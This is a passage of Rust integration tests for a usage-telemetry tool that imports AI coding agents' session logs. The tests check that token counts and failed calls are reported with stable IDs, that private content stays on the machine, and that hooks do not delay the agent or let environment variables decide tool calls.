            "type": "message", "id": format!("entry-{at}"), "timestamp": saved.to_rfc3339(),
            "message": {
                "role": "assistant", "model": model, "timestamp": at, "stopReason": reason,
                "errorMessage": "PRIVATE_ERROR",
                "usage": {"input": tokens, "output": 0, "cacheRead": 0, "cacheWrite": 0},
                "content": []
            }
        }))
    }

    /// A request beside the conversation as omp saves it.
    fn supporting_call(id: &str, at: u64, reason: &str, tokens: u64) -> String {
        let saved = chrono::DateTime::from_timestamp_millis(at as i64).unwrap();
        session_line(json!({
            "type": "model_usage", "id": id, "timestamp": saved.to_rfc3339(),
            "purpose": "PRIVATE_PURPOSE", "model": "demo-small", "stopReason": reason,
            "errorMessage": "PRIVATE_ERROR", "completion": {"prompt": "PRIVATE_PROMPT"},
            "usage": {"input": tokens, "output": 0, "cacheRead": 0, "cacheWrite": 0}
        }))
    }

    /// Failed calls of one usage record: its own, then those that recorded no tokens.
    fn failed_calls(span: &Value) -> (Option<i64>, Vec<(String, i64, i64)>) {
        let list = |key: &str| -> Vec<Value> {
            let attributes = span["attributes"].as_array().unwrap();
            let found = attributes.iter().find(|a| a["key"] == key);
            found.map_or_else(Vec::new, |a| {
                a["value"]["arrayValue"]["values"]
                    .as_array()
                    .unwrap()
                    .clone()
            })
        };
        let number = |value: &Value| {
            let value = &value["intValue"];
            value
                .as_i64()
                .or_else(|| value.as_str()?.parse().ok())
                .unwrap()
        };
        let models = list("gentrail.usage.tokenless.models");
        let calls = list("gentrail.usage.tokenless.calls");
        let failed = list("gentrail.usage.tokenless.failed");
        assert!(models.len() == calls.len() && models.len() == failed.len());
        let tokenless = models.iter().zip(calls.iter().zip(&failed));
        (
            number_attribute(span, "gentrail.usage.failed_calls"),
            tokenless
                .map(|(model, (calls, failed))| {
                    let model = model["stringValue"].as_str().unwrap().to_owned();
                    (model, number(calls), number(failed))
                })
                .collect(),
        )
    }

    #[test]
    fn failed_calls_are_reported_with_the_next_usage_record_and_never_as_usage() {
        const DAY: u64 = 86_400_000;
        let now = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_millis() as u64;
        let server = MockServer::start("failed-calls", "allow");
        server.set_controls("200 OK", json!({"controls": {}, "session_project": "on"}));
        for agent in [Agent::Omp, Agent::Pi] {
            let temp = tempfile::tempdir().unwrap();
            let home = temp.path().canonicalize().unwrap();
            let name = agent.name();
            connect(&server, &home, agent, "failed-calls");
            let main = home.join(format!(".{name}/agent/sessions/-demo-/main-1.jsonl"));
            append(
                &main,
                &session_line(json!({"type": "session", "id": "main-1", "cwd": "/work/acme-api"})),
            );
            for (at, model, reason, tokens) in [
                (now - 20 * DAY, "demo-model", "stop", 100),
                (now - 19 * DAY, "demo-neon", "error", 0),
                (now - 18 * DAY, "demo-neon", "error", 0),
                // The user stopped this one, so the model didn't fail.
                (now - 17 * DAY, "demo-neon", "aborted", 0),
                // A model on this computer reports no tokens.
                (now - 16 * DAY, "demo-local", "stop", 0),
                (now - DAY, "demo-neon", "error", 40),
            ] {
                if at == now - DAY {
                    // Requests beside the conversation have no usage record, not
                    // even with tokens. One repeats an answer.
                    for (id, at, reason, tokens) in [
                        (1, now - 15 * DAY, "error", 0),
                        (2, now - 14 * DAY, "stop", 30),
                        (3, now - 13 * DAY, "aborted", 0),
                        (4, now - 20 * DAY, "stop", 100),
                    ] {
                        let id = if id == 4 {
                            format!("entry-{at}")
                        } else {
                            format!("title-{id}")
                        };
                        append(&main, &supporting_call(&id, at, reason, tokens));
                    }
                }
                append(&main, &ended_call(at, model, reason, tokens));
            }
            let first = (Some(0), vec![]);
            let second = (
                Some(1),
                vec![
                    ("demo-local".to_owned(), 1, 0),
                    ("demo-neon".to_owned(), 2, 2),
                    ("demo-small".to_owned(), 2, 1),
                ],
            );
            let mut stored = StoredUsage::default();
            report_response(&home, name, &main, now - DAY);
            assert_eq!(stored.receive(&server), (1, 1));
            let live = stored.0.values().next().unwrap();
            assert_eq!(failed_calls(live), second);
            // Only omp has requests beside the conversation. One has tokens.
            let mut beside = SideCounts::default();
            if agent == Agent::Omp {
                beside.0.insert("other".to_owned(), [1, 0, 1]);
            }
            assert_eq!(side_counts(std::slice::from_ref(live)), beside);

            // The window leaves out the failed calls but not the record that
            // reports them, so every import sends the same record.
            let recent = ImportOptions {
                window_days: Some(7),
                ..whole_history()
            };
            import_history_with_options(&home, agent, &recent, None).unwrap();
            assert_eq!(stored.receive(&server), (1, 0));

            // The last failure has no usage record after it yet.
            append(&main, &ended_call(now - 1_000, "demo-neon", "error", 0));
            let import = import_history_with_options(&home, agent, &whole_history(), None).unwrap();
            assert_eq!(import.usage_records_found, 2);
            let batches = server.take_otlp();
            assert!(!serde_json::to_string(&batches).unwrap().contains("PRIVATE"));
            let found: BTreeSet<_> = otlp_spans(&batches).iter().map(failed_calls).collect();
            assert_eq!(found, BTreeSet::from([first, second]));
            import_history_with_options(&home, agent, &whole_history(), None).unwrap();
            assert_eq!(stored.receive(&server), (2, 1));
            assert_eq!(stored.tokens(), 140);
        }
    }

    #[test]
    fn a_live_usage_report_sends_no_more_than_an_import_and_only_known_counts() {
        let server = MockServer::start("live-private", "allow");
        let temp = tempfile::tempdir().unwrap();
        let home = temp.path().canonicalize().unwrap();
        let main = home.join(".omp/agent/sessions/-demo-/main-1.jsonl");
        append(
            &main,
            &session_line(
                json!({"type": "session", "id": "main-1", "cwd": "/work/client/acme-api"}),
            ),
        );
        append(
            &main,
            &response_line(1, json!({"input": 100, "output": 0, "cacheWrite": null})),
        );
        append(&main, &response_line(2, json!({})));
        let first = || {
            report_response(&home, "omp", &main, RESPONSE_AT + 60_000);
            server.take_otlp()
        };

        // Without an account nothing is sent, noted or asked.
        assert!(first().is_empty());
        assert!(!home.join(".gentrail/live-usage").exists());

        // The server keeps the first copy. Don't send one while it's unknown
        // whether the organization wants folder names in it.
        connect(&server, &home, Agent::Omp, "live-private");
        server.set_controls("503 Service Unavailable", json!({}));
        assert!(first().is_empty());

        server.set_controls("200 OK", json!({"controls": {}}));
        let hidden = first();
        assert!(!serde_json::to_string(&hidden).unwrap().contains("acme-api"));
        server.set_controls("200 OK", json!({"controls": {}, "session_project": "on"}));
        let posts = first();
        let payload = serde_json::to_string(&posts).unwrap();
        for private in ["PRIVATE", "/work", "client/", ".omp", "main-1.jsonl"] {
            assert!(!payload.contains(private), "{private} left the machine");
        }
        let spans = otlp_spans(&posts);
        assert_eq!(spans.len(), 1, "tool calls have their own reports");
        let span = &spans[0];
        assert_eq!(
            span_text(span, "gentrail.session.project"),
            Some("acme-api")
        );
        let count = |key: &str| number_attribute(span, key);
        assert_eq!(count("gen_ai.usage.input_tokens"), Some(100));
        assert_eq!(count("gen_ai.usage.output_tokens"), Some(0));
        assert_eq!(count("gen_ai.usage.total_tokens"), Some(100));
        for unknown in [
            "gen_ai.usage.cache_read.input_tokens",
            "gentrail.usage.cache_read_tokens",
            "gen_ai.usage.cache_creation.input_tokens",
            "gentrail.usage.cache_write_5m_tokens",
            "gentrail.usage.cache_write_1h_tokens",
            // This record doesn't say how the call ended.
            "gentrail.usage.failed_calls",
        ] {
            assert_eq!(count(unknown), None, "{unknown}");
        }
        assert!(!payload.contains("cost"));

        // An import reads only the agent's own session folder.
        let elsewhere = home.join("elsewhere.jsonl");
        fs::copy(&main, &elsewhere).unwrap();
        report_response(&home, "omp", &elsewhere, RESPONSE_AT + 60_000);
        assert!(server.take_otlp().is_empty());
    }

    #[test]
    fn a_connected_extension_reports_usage_without_holding_up_the_agent() {
        let temp = tempfile::tempdir().unwrap();
        let home = temp.path().canonicalize().unwrap();
        if !isolated_command("node", &home)
            .arg("--version")
            .output()
            .is_ok_and(|out| out.status.success())
        {
            return;
        }
        let server = MockServer::start("live-extension", "allow");
        let gentrail = |args: &[&str]| {
            let output = isolated_command(support::gentrail_bin(), &home)
                .args(args)
                .args(["--agent", "omp"])
                .output()
                .unwrap();
            assert!(output.status.success(), "{output:?}");
        };
        let extension = home.join(".omp/agent/extensions/gentrail-local-user.js");
        // An agent that was never connected has nobody to report to.
        gentrail(&["hooks", "install", "--mode", "observe"]);
        let local = fs::read_to_string(&extension).unwrap();
        assert!(!local.contains("message_end"));
        gentrail(&["hooks", "remove"]);

        connect(&server, &home, Agent::Omp, "live-extension");
        gentrail(&["setup", "--mode", "enforce", "--import", "no"]);
        let main = home.join(".omp/agent/sessions/-demo-/main-1.jsonl");
        fs::create_dir_all(main.parent().unwrap()).unwrap();
        // omp creates the file only after it has told the extension.
        let script = r#"
        import {appendFileSync, readFileSync} from "node:fs";
        const [file, text, timestamp, executable, stdin] = process.argv.slice(1);
        let source = readFileSync(".omp/agent/extensions/gentrail-local-user.js", "utf8");
        if (executable) source = source.replace(/"executable":"[^"]*"/, '"executable":' + JSON.stringify(executable));
        // As when the agent exits before a pending write: the pipe closes with nothing in it.
        if (stdin === "cut") source = source.replace('import { spawn } from "node:child_process";', `
          import { spawn as start } from "node:child_process";
          const spawn = (...args) => {
            const child = start(...args);
            if (child.stdin) child.stdin.end = () => child.stdin.destroy();
            return child;
          };`);
        const extension = await import("data:text/javascript;base64," + Buffer.from(source).toString("base64"));
        const handlers = {};
        extension.default({on(name, handler) { handlers[name] = handler; }});
        const ctx = {sessionManager:{getSessionId:()=>"main-1", getSessionFile:()=>file}};
        const usage = {input:100, output:20, cacheRead:0, cacheWrite:0, cost:{total:0.5}};
        const content = [{type:"text", text:"PRIVATE_REPLY"}];
        const end = (message, context) => {
          const started = performance.now();
          const result = handlers.message_end({type:"message_end", message}, context);
          if (result !== undefined) throw new Error("the event was changed");
          return performance.now() - started;
        };
        end({role:"user", content, timestamp:Number(timestamp)}, ctx);
        end({role:"assistant", content, timestamp:Number(timestamp)}, ctx);
        end({role:"assistant", content, usage, timestamp:Number(timestamp)}, {});
        const took = end({role:"assistant", content, usage, timestamp:Number(timestamp)}, ctx);
        if (took > 500) throw new Error("the agent waited " + took + " ms");
        if (text) appendFileSync(file, text);
    "#;
        let header = session_line(json!({"type": "session", "id": "main-1", "cwd": "/work/demo"}));
        let usage = json!({"input": 100, "output": 20, "cacheRead": 0, "cacheWrite": 0});
        let text = header + &response_line(1, usage);
        let timestamp = (RESPONSE_AT + 60_000).to_string();
        let run = |text: &str, executable: &str, stdin: &str| {
            let started = std::time::Instant::now();
            let output = isolated_command("node", &home)
                .args(["--input-type=module", "-e", script])
                .args([main.to_str().unwrap(), text, &timestamp, executable, stdin])
                .output()
                .unwrap();
            assert!(output.status.success(), "{output:?}");
            started.elapsed()
        };
        let wait_for = |ready: &dyn Fn() -> bool| {
            for _ in 0..100 {
                if ready() {
                    return;
                }
                thread::sleep(std::time::Duration::from_millis(100));
            }
            panic!("nothing arrived");
        };

        let reported = || {
            wait_for(&|| !server.received_otlp.lock().unwrap().is_empty());
            let spans = otlp_spans(&server.take_otlp());
            assert_eq!(spans.len(), 1);
            assert_eq!(
                number_attribute(&spans[0], "gen_ai.usage.total_tokens"),
                Some(120)
            );
        };
        run(&text, "", "");
        reported();
        // An agent that exits at once, as after a one-shot run, still reports.
        run("", "", "cut");
        reported();

        // A slow or missing program changes nothing for the agent, and what it is
        // told has no message content in it.
        let slow = home.join("slow");
        let seen = home.join("seen.json");
        fs::write(
            &slow,
            format!(
                "#!/bin/sh\n{{ cat; printf %s \"$GENTRAIL_HOOK_EVENT\"; }} > '{}.part'\necho \"$@\" > '{0}.args'\nmv '{0}.part' '{0}'\nsleep 10\n",
                seen.display()
            ),
        )
        .unwrap();
        use std::os::unix::fs::PermissionsExt as _;
        fs::set_permissions(&slow, fs::Permissions::from_mode(0o700)).unwrap();
        assert!(run("", slow.to_str().unwrap(), "") < std::time::Duration::from_secs(10));
        wait_for(&|| seen.exists());
        let told: Value = serde_json::from_slice(&fs::read(&seen).unwrap()).unwrap();
        assert_eq!(
            told,
            json!({"hook_event_name": "MessageEnd", "session_file": main, "timestamp": RESPONSE_AT + 60_000})
        );
        // Other users of the machine can see arguments.
        let args = fs::read_to_string(home.join("seen.json.args")).unwrap();
        assert!(!args.contains("main-1"), "{args}");
        run("", "/nonexistent/gentrail", "");
    }

    #[test]
    fn an_event_in_the_environment_reports_usage_but_never_decides_a_tool_call() {
        let server = MockServer::start("live-environment", "allow");
        let temp = tempfile::tempdir().unwrap();
        let home = temp.path().canonicalize().unwrap();
        let rules = home.join(".config/gentrail/rules.json");
        fs::create_dir_all(rules.parent().unwrap()).unwrap();
        fs::write(
            &rules,
            r#"{"rules":[{"name":"no-forbidden","action":"BLOCK","condition":{"cel":"e.tool_name == 'forbidden'"}}]}"#,
        )
        .unwrap();
        let hook = |variable: &str, stdin: &str| {
            let mut child = isolated_command(support::gentrail_bin(), &home)
                .args(["hook", "--scope", "user", "--mode", "enforce", "--home"])
                .arg(&home)
                .args(["--agent", "omp"])
                .env("GENTRAIL_HOOK_EVENT", variable)
                .stdin(std::process::Stdio::piped())
                .stdout(std::process::Stdio::piped())
                .stderr(std::process::Stdio::piped())
                .spawn()
                .unwrap();
            let mut pipe = child.stdin.take().unwrap();
            pipe.write_all(stdin.as_bytes()).unwrap();
            drop(pipe);
            child.wait_with_output().unwrap().status.code()
        };
        let call = |tool: &str| {
            json!({"hook_event_name": "PreToolUse", "tool_name": tool, "tool_input": {}})
                .to_string()
        };
        let main = home.join(".omp/agent/sessions/-demo-/main-1.jsonl");
        append(
            &main,
            &session_line(json!({"type": "session", "id": "main-1", "cwd": "/work/demo"})),
        );
        append(
            &main,
            &response_line(1, json!({"input": 100, "output": 20})),
        );
        let response = json!({
            "hook_event_name": "MessageEnd", "session_file": main,
            "timestamp": RESPONSE_AT + 60_000
        })
        .to_string();

        // Whatever the variable holds, a tool call is decided from stdin.
        for variable in [response.as_str(), &call("read"), "not json", ""] {
            assert_eq!(hook(variable, &call("forbidden")), Some(2), "{variable}");
            assert_eq!(hook(variable, &call("read")), Some(0), "{variable}");
        }
        // A tool call in the variable is never checked, with or without stdin.
        assert_eq!(hook(&call("forbidden"), &call("read")), Some(0));
        assert_eq!(hook(&call("forbidden"), ""), Some(0));

        connect(&server, &home, Agent::Omp, "live-environment");
        server.set_controls("200 OK", json!({"controls": {}}));
        // A call on stdin doesn't also send what the variable holds.
        assert_eq!(hook(&response, &call("forbidden")), Some(2));
        assert!(
            uploaded_spans(&server)
                .iter()
                .all(|span| span_text(span, "gentrail.usage.record") != Some("true"))
        );
        server.take_otlp();
        assert_eq!(hook(&response, ""), Some(0));
        let spans = otlp_spans(&server.take_otlp());
        assert_eq!(spans.len(), 1);
        assert_eq!(
            number_attribute(&spans[0], "gen_ai.usage.total_tokens"),
            Some(120)
        );
    }
}

// Regression: a reader that numbered more or fewer lines than 0.8.16 gave new IDs to
// every call below them, and the next import counted those calls twice.
#[test]
fn every_call_keeps_the_id_that_release_0_8_16_gave_it() {
    use sha2::Digest as _;
    #[derive(serde::Deserialize)]
    struct File {
        agent: String,
        fixture: String,
        path: String,
        /// The model or tool of a call, its session, and its number or ID.
        records: BTreeMap<String, (String, String)>,
    }
    let files: Vec<File> = serde_json::from_str(include_str!("fixtures/record_ids.json")).unwrap();
    let server = MockServer::start("record-ids", "allow");
    let temp = tempfile::tempdir().unwrap();
    let home = temp.path().canonicalize().unwrap();
    let fixtures = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("tests/fixtures");
    for file in &files {
        let (from, to) = (fixtures.join(&file.fixture), home.join(&file.path));
        fs::create_dir_all(to.parent().unwrap()).unwrap();
        if to.extension().unwrap() != "db" {
            fs::copy(from, to).unwrap();
            continue;
        }
        let conversation = to.file_stem().unwrap().to_str().unwrap();
        let trajectory = conversation.replace("conversation", "trajectory");
        let db = rusqlite::Connection::open(&to).unwrap();
        db.execute_batch(&fs::read_to_string(from).unwrap())
            .unwrap();
        db.execute_batch(&format!(
            "CREATE TABLE trajectory_meta (trajectory_id TEXT, cascade_id TEXT);
             INSERT INTO trajectory_meta VALUES ('{trajectory}', '{conversation}');"
        ))
        .unwrap();
    }
    let helpers =
        home.join(".gemini/antigravity-cli/brain/conversation-main/.system_generated/subagents");
    fs::create_dir_all(&helpers).unwrap();
    let helper = json!({"conversationId": "conversation-helper"});
    fs::write(helpers.join("helper.json"), helper.to_string()).unwrap();

    for agent in [
        Agent::Claude,
        Agent::Codex,
        Agent::Pi,
        Agent::Omp,
        Agent::Agy,
    ] {
        let client = agent.name();
        connect(&server, &home, agent, "record-ids");
        import_history_with_options(&home, agent, &whole_history(), None).unwrap();
        let mut sent = BTreeSet::new();
        for span in uploaded_spans(&server) {
            let name = if span_text(&span, "gentrail.usage.record") == Some("true") {
                span_text(&span, "gen_ai.request.model")
            } else {
                span_text(&span, "gen_ai.tool.name")
            };
            if let Some(name) = name {
                let id = span["traceId"].as_str().unwrap().to_owned();
                sent.insert((name.to_owned(), id));
            }
        }
        let mut expected = BTreeSet::new();
        for file in files.iter().filter(|file| file.agent == client) {
            let path = home.join(&file.path).display().to_string();
            for (name, (session, record)) in &file.records {
                let known = format!("{client}\0history-import\0gentrail-{client}\0{session}");
                let seed = if name.starts_with("model-") {
                    format!("usage\0{known}\0import:{path}#{record}\0{name}")
                } else {
                    format!("execution\0{known}\0{record}")
                };
                let id = &format!("{:x}", sha2::Sha256::digest(seed.as_bytes()))[..32];
                expected.insert((name.clone(), id.to_owned()));
            }
        }
        // Calls that 0.8.16 couldn't read can come on top, with names of their own.
        sent.retain(|(name, _)| expected.iter().any(|(known, _)| known == name));
        assert!(expected.len() > 30, "{client}");
        assert_eq!(sent, expected, "{client}");
    }
}

const CODEX_TOKENS: u64 = 1100;

fn codex_line(at: chrono::DateTime<chrono::Utc>, kind: &str, payload: Value) -> Value {
    json!({"timestamp": at.to_rfc3339(), "type": kind, "payload": payload})
}

fn codex_usage(count: u64) -> Value {
    json!({"input_tokens": 1000 * count, "cached_input_tokens": 400 * count,
        "cache_write_input_tokens": 0, "output_tokens": 100 * count,
        "reasoning_output_tokens": 0, "total_tokens": CODEX_TOKENS * count})
}

fn codex_response(at: chrono::DateTime<chrono::Utc>, thread: &str, id: &str) -> Value {
    codex_line(
        at,
        "token_usage_record",
        json!({"thread_id": thread, "turn_id": "turn", "response_id": id, "model": "gpt-5.5",
            "usage": codex_usage(1), "thread_token_usage": codex_usage(1)}),
    )
}

/// The event that Codex writes when the tool calls of a response are done.
fn codex_event(at: chrono::DateTime<chrono::Utc>, count: u64) -> Value {
    let info = json!({"total_token_usage": codex_usage(count), "last_token_usage": codex_usage(1)});
    codex_line(
        at,
        "event_msg",
        json!({"type": "token_count", "info": info}),
    )
}

fn codex_start(at: chrono::DateTime<chrono::Utc>, thread: &str) -> Vec<Value> {
    vec![
        codex_line(
            at,
            "session_meta",
            json!({"id": thread, "cwd": "/work/shop"}),
        ),
        codex_line(
            at,
            "turn_context",
            json!({"turn_id": "turn", "model": "gpt-5.4"}),
        ),
    ]
}

/// Imports a Codex file with these lines. Returns the lines (from 0) that name the sent
/// calls, with the model that the ID has.
fn import_codex(
    home: &std::path::Path,
    server: &MockServer,
    session: &str,
    lines: &[Value],
    end: chrono::DateTime<chrono::Utc>,
    resume: bool,
) -> Vec<(usize, &'static str)> {
    use sha2::Digest as _;
    let path = home.join(".codex/sessions/2026/12/20/rollout-file.jsonl");
    fs::create_dir_all(path.parent().unwrap()).unwrap();
    let text: String = lines.iter().map(|line| format!("{line}\n")).collect();
    if fs::read_to_string(&path).ok().as_deref() != Some(text.as_str()) {
        fs::write(&path, text).unwrap();
    }
    gentrail_local::saas::import_history_in_scope(
        home,
        Agent::Codex,
        &ImportOptions {
            resume,
            ..whole_history()
        },
        None,
        end.into(),
        &Scope::User,
    )
    .unwrap();
    let id = |line: usize, model: &str| {
        let seed = format!(
            "usage\0codex\0history-import\0gentrail-codex\0{session}\0import:{}#{line}\0{model}",
            path.display()
        );
        format!("{:x}", sha2::Sha256::digest(seed.as_bytes()))[..32].to_owned()
    };
    uploaded_spans(server)
        .iter()
        .filter(|span| span_text(span, "gentrail.usage.record") == Some("true"))
        .map(|span| {
            let sent = span["traceId"].as_str().unwrap();
            (0..lines.len())
                .flat_map(|line| [(line, "gpt-5.4"), (line, "gpt-5.5")])
                .find(|(line, model)| id(*line, model) == sent)
                .unwrap()
        })
        .collect()
}

// Integration: progress that an older version saved belongs to its own readers. After an
// update an import must read the unchanged file again, or a call that the older version
// could not read stays missing. The IDs stay the same, so the server adds only that call.
#[test]
fn an_import_after_an_update_reads_files_again_that_an_older_version_finished() {
    let server = MockServer::start("codex-update", "allow");
    let temp = tempfile::tempdir().unwrap();
    let home = temp.path().canonicalize().unwrap();
    connect(&server, &home, Agent::Codex, "codex-update");
    let now = chrono::DateTime::<chrono::Utc>::from(std::time::SystemTime::now());
    let at = now - chrono::Duration::days(9);
    let mut lines = codex_start(at, "main");
    lines.push(codex_event(at, 1));
    // Versions up to 0.8.16 could not read this one.
    lines.push(codex_response(at, "main", "alone"));
    let import = || import_codex(&home, &server, "main", &lines, now, true);
    let all = import();
    assert_eq!(all, [(2, "gpt-5.4"), (3, "gpt-5.5")]);
    assert_eq!(import(), []);

    let path = home.join(".gentrail/history-import-state.json");
    let state: BTreeMap<String, Value> = serde_json::from_slice(&fs::read(&path).unwrap()).unwrap();
    let older: BTreeMap<String, Value> = state
        .into_iter()
        .map(|(key, files)| {
            let (_, epoch) = key.rsplit_once(':').unwrap();
            (format!("v3:{}:{epoch}", "0".repeat(64)), files)
        })
        .collect();
    assert_eq!(older.len(), 1);
    fs::write(&path, serde_json::to_vec(&older).unwrap()).unwrap();

    assert_eq!(import(), all);
    assert_eq!(import(), []);
}

// Regression: a response with only a `token_usage_record` was not sent. One that also
// has an event must keep the ID of the event, or the server counts it a second time.
#[test]
fn a_codex_response_keeps_the_id_of_its_event_and_a_lone_record_has_its_own() {
    let server = MockServer::start("codex-records", "allow");
    let temp = tempfile::tempdir().unwrap();
    let home = temp.path().canonicalize().unwrap();
    connect(&server, &home, Agent::Codex, "codex-records");
    let now = chrono::DateTime::<chrono::Utc>::from(std::time::SystemTime::now());
    let at = now - chrono::Duration::hours(2);
    let mut lines = codex_start(at, "main");
    lines.extend([
        codex_response(at, "main", "r1"),
        codex_event(at, 1),
        // A remote compaction.
        codex_response(at, "main", "r2"),
        codex_response(at, "main", "r3"),
        codex_event(at, 2),
        // The same response again.
        codex_response(at, "main", "r1"),
        codex_line(
            at,
            "event_msg",
            json!({"type": "task_complete", "turn_id": "turn"}),
        ),
    ]);
    let sent = import_codex(&home, &server, "main", &lines, now, true);
    // The event has the model of the turn in its ID, as in 0.8.16.
    assert_eq!(sent, [(3, "gpt-5.4"), (4, "gpt-5.5"), (6, "gpt-5.4")]);
    // The file is known now.
    let again = import_codex(&home, &server, "main", &lines, now, true);
    assert_eq!(again, []);
}

// Regression: paginated history has a prompt as an item. The import takes the task of a
// call from the turn, so the item must change neither the task nor the ID, and its text
// must stay on the computer.
#[test]
fn a_codex_prompt_in_an_item_changes_nothing_in_an_import() {
    let server = MockServer::start("codex-items", "allow");
    let now = chrono::DateTime::<chrono::Utc>::from(std::time::SystemTime::now());
    let at = now - chrono::Duration::hours(2);
    let temp = tempfile::tempdir().unwrap();
    let home = temp.path().canonicalize().unwrap();
    connect(&server, &home, Agent::Codex, "codex-items");
    let path = home.join(".codex/sessions/2026/12/20/rollout-file.jsonl");
    fs::create_dir_all(path.parent().unwrap()).unwrap();
    let event = |payload: Value| codex_line(at, "event_msg", payload);
    let mut sent = Vec::new();
    for prompt in [
        json!({"type": "user_message", "message": "private canary"}),
        json!({"type": "item_completed", "turn_id": "turn", "item": {"type": "UserMessage",
            "content": [{"type": "text", "text": "private canary"}]}}),
    ] {
        let mut lines = codex_start(at, "main");
        for turn in ["one", "two"] {
            let call = json!({"type": "function_call", "name": "exec_command",
                "call_id": turn, "arguments": "{}"});
            let count = u64::from(turn == "two") + 1;
            lines.extend([
                event(json!({"type": "task_started", "turn_id": turn})),
                codex_line(
                    at,
                    "turn_context",
                    json!({"turn_id": turn, "model": "gpt-5.4"}),
                ),
                event(prompt.clone()),
                codex_response(at, "main", turn),
                codex_line(at, "response_item", call),
                codex_event(at, count),
                // A second prompt in the same turn.
                event(prompt.clone()),
                event(json!({"type": "task_complete", "turn_id": turn})),
            ]);
        }
        let text: String = lines.iter().map(|line| format!("{line}\n")).collect();
        fs::write(&path, text).unwrap();
        import_history_with_options(&home, Agent::Codex, &whole_history(), None).unwrap();
        let spans = uploaded_spans(&server);
        let is_usage = |span: &&Value| span_text(span, "gentrail.usage.record") == Some("true");
        let turns: BTreeSet<_> = spans
            .iter()
            .filter(is_usage)
            .map(|span| span_text(span, "gentrail.usage.turn_id"))
            .collect();
        assert_eq!((spans.iter().filter(is_usage).count(), turns.len()), (2, 2));
        assert!(!format!("{spans:?}").contains("canary"));
        sent.push(spans);
    }
    assert_eq!(sent[0], sent[1]);
}

// Regression: an import between a record and its event gave the response the ID of its
// record, and the next import sent it again with the ID of the event.
#[test]
fn a_codex_response_waits_for_its_event_for_seven_days() {
    let start = chrono::DateTime::<chrono::Utc>::from(std::time::SystemTime::now())
        - chrono::Duration::days(20);
    let week = chrono::Duration::days(7);
    let second = chrono::Duration::seconds(1);
    let mut open = codex_start(start, "main");
    open.push(codex_response(start, "main", "r1"));
    let mut done = open.clone();
    done.push(codex_event(start + second, 1));
    let end = |kind: &str| {
        codex_line(
            start + second,
            "event_msg",
            json!({"type": kind, "turn_id": "turn"}),
        )
    };
    let left = [open.clone(), vec![end("task_complete")]].concat();
    let left_newer = [open.clone(), vec![end("turn_complete")]].concat();
    // Codex can write the event of an interrupted turn in the next one.
    let aborted = [open.clone(), vec![end("turn_aborted")]].concat();
    let next = codex_line(
        start + second,
        "turn_context",
        json!({"turn_id": "next", "model": "gpt-5.4"}),
    );
    let mut late = aborted.clone();
    late.extend([end("task_started"), next, codex_event(start + second, 1)]);
    let (event, record, late_event) = ((3, "gpt-5.4"), (2, "gpt-5.5"), (6, "gpt-5.4"));
    for (name, lines, later, expected) in [
        ("the event comes", &done, second * 2, vec![event]),
        ("the turn ends", &left, second * 2, vec![record]),
        ("another name for it", &left_newer, second * 2, vec![record]),
        ("an interrupt", &aborted, week - second, vec![]),
        ("a week after an interrupt", &aborted, week, vec![record]),
        ("a late event", &late, second * 2, vec![late_event]),
        ("almost a week", &open, week - second, vec![]),
        ("a week", &open, week, vec![record]),
        ("more than a week", &open, week + second, vec![record]),
    ] {
        let server = MockServer::start("codex-wait", "allow");
        let temp = tempfile::tempdir().unwrap();
        let home = temp.path().canonicalize().unwrap();
        connect(&server, &home, Agent::Codex, "codex-wait");
        let first = import_codex(&home, &server, "main", &open, start + second, true);
        assert_eq!(first, [], "{name}");
        // The second import also reads a file that didn't change.
        let sent = import_codex(&home, &server, "main", lines, start + later, true);
        assert_eq!(sent, expected, "{name}");
    }
}

// Regression: a fork copies the records of the first session. Only that session sends a
// response that has no event.
#[test]
fn a_fork_does_not_send_the_lone_records_that_it_copied() {
    let server = MockServer::start("codex-fork", "allow");
    let temp = tempfile::tempdir().unwrap();
    let home = temp.path().canonicalize().unwrap();
    connect(&server, &home, Agent::Codex, "codex-fork");
    let now = chrono::DateTime::<chrono::Utc>::from(std::time::SystemTime::now());
    let at = now - chrono::Duration::hours(2);
    let end = || {
        codex_line(
            at,
            "event_msg",
            json!({"type": "task_complete", "turn_id": "turn"}),
        )
    };
    let mut lines = vec![codex_line(
        at,
        "session_meta",
        json!({"id": "fork", "forked_from_id": "main", "cwd": "/work/shop"}),
    )];
    lines.extend(codex_start(at, "main"));
    lines.extend([codex_response(at, "main", "r1"), end()]);
    lines.extend([codex_response(at, "fork", "r2"), end()]);
    // As in 0.8.16, the ID has the session that the file names last.
    let sent = import_codex(&home, &server, "main", &lines, now, true);
    assert_eq!(sent, [(5, "gpt-5.5")]);
}

// Regression: the folder in a line that 0.8.16 couldn't read left out a file of the
// project. Such a folder must not bring in a file either.
#[test]
fn the_folder_of_an_odd_line_does_not_decide_the_project_of_a_file() {
    let server = MockServer::start("odd-folder", "allow");
    let temp = tempfile::tempdir().unwrap();
    let home = temp.path();
    connect(&server, home, Agent::Claude, "odd-folder");
    let folder = home.join(".claude/projects/-work-demo");
    fs::create_dir_all(&folder).unwrap();
    let call = |id: &str, cwd: Option<&str>| {
        let mut line = claude_call("main", id);
        line["cwd"] = json!(cwd);
        line
    };
    let odd = |cwd: &str| {
        let mut line = call("odd", Some(cwd));
        line["message"]["metadata"] = json!("text");
        line
    };
    let import = |lines: &[Value]| {
        let text: String = lines.iter().map(|line| format!("{line}\n")).collect();
        fs::write(folder.join("main.jsonl"), text).unwrap();
        let scope = Scope::Dir("/work/demo".into());
        let end = std::time::SystemTime::now() + std::time::Duration::from_secs(1 << 30);
        gentrail_local::saas::import_history_in_scope(
            home,
            Agent::Claude,
            &whole_history(),
            None,
            end,
            &scope,
        )
        .unwrap();
        usage_trace_ids(&server).into_keys().collect::<Vec<_>>()
    };
    let (inside, outside) = ("/work/demo", "/work/other");
    let known = |cwd| [call("a", cwd), call("b", cwd)];
    let [a, b] = known(Some(inside));
    // A call that ran elsewhere isn't sent.
    for lines in [
        [a.clone(), odd(outside), b.clone()],
        [a.clone(), b.clone(), odd(outside)],
        [odd(outside), a.clone(), b.clone()],
    ] {
        assert_eq!(import(&lines), ["claude-a", "claude-b"]);
    }
    assert_eq!(
        import(&[a, odd(inside), b]),
        ["claude-a", "claude-b", "claude-odd"]
    );
    for cwd in [None, Some(outside)] {
        let [a, b] = known(cwd);
        assert!(import(&[odd(inside), a, b]).is_empty(), "{cwd:?}");
    }
}

/// One session file with a call for each ID, as the agent writes it.
fn write_calls(agent: Agent, path: &std::path::Path, session: &str, calls: &[String]) {
    let mut lines = Vec::new();
